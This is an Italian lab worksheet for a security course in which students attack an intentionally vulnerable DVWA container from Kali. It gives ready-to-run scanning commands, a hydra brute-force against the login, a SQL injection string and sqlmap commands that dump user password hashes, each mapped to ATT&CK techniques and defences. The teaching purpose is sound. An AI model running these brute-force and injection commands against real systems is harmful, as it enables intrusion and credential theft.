# Esercizi del laboratorio Docker (Kali → bersaglio DVWA)

Prima leggi il **[README](README.md)**: si attacca **solo** il bersaglio del laboratorio. Apri il terminale Kali (`http://localhost:7681`) e segui gli esercizi nell'ordine della Kill Chain del gioco. Il bersaglio si chiama `bersaglio`.

## Fase 1 — Ricognizione (carte: Nmap, Dirb, Nikto)
```bash
nmap -sV bersaglio                 # porte e servizi
whatweb http://bersaglio/          # tecnologie del sito
dirb http://bersaglio/             # cartelle nascoste
nikto -h http://bersaglio/         # configurazioni web insicure
```
ATT&CK: T1595 Active Scanning · T1046 Network Service Discovery.
Difesa: IDS/firewall e WAF (carte Firewall, WAF, Analisi dei log web).

## Fase 3-4 — Accesso: forzare il login (carta: Credential stuffing)
DVWA ha un login a `http://bersaglio/login.php`. Forzatura con una piccola lista:
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt.gz bersaglio \
  http-post-form "/login.php:username=^USER^&password=^PASS^:Login failed"
```
(La password giusta di DVWA è `password`.)
ATT&CK: T1110 Brute Force. Difesa: password forti, blocco tentativi, MFA (carta MFA · M1032).

## Fase 5 — SQL injection vera (carte: SQL injection, Download del dump)
1. Apri `http://bersaglio/` nel browser, login `admin` / `password`.
2. In **DVWA Security** metti **low**. Vai su **SQL Injection**.
3. Nel campo `id` prova a mano:
   ```
   1' OR '1'='1
   ```
4. In automatico con sqlmap (prendi il cookie PHPSESSID dagli strumenti sviluppatore del browser):
   ```bash
   sqlmap -u "http://bersaglio/vulnerabilities/sqli/?id=1&Submit=Submit" \
     --cookie="security=low; PHPSESSID=IL_TUO" --batch --dbs
   sqlmap -u "http://bersaglio/vulnerabilities/sqli/?id=1&Submit=Submit" \
     --cookie="security=low; PHPSESSID=IL_TUO" --batch -D dvwa -T users --dump
   ```
Cosa aspettarti: gli utenti con gli hash delle password.
ATT&CK: T1190 · T1213. Difesa: query parametrizzate, WAF (M1050), DLP (carta DLP · M1057).
**Prova della difesa:** rimetti DVWA su security **high** e riprova: non funziona più.

## Fase 5 bis — Metasploit (carta: Exploit pubblico)
Il framework è installato. Per prendere confidenza:
```bash
msfconsole -q
search dvwa
search type:exploit platform:linux
```
ATT&CK: T1190. Difesa: patch e hardening (carte Patch management · M1051, Hardening).

## Fase 7 — Impatto
Nel laboratorio **ci si ferma**: niente cancellazioni o cifrature. L'impatto si studia nel gioco. A prova dell'accesso basta un file:
```bash
echo "accesso dimostrato - esercitazione corso" > /root/PROVA_LAB.txt
```

Compila la **[scheda_studente.md](../lab/scheda_studente.md)**: per ogni attacco riuscito, scrivi la difesa che l'avrebbe fermato.
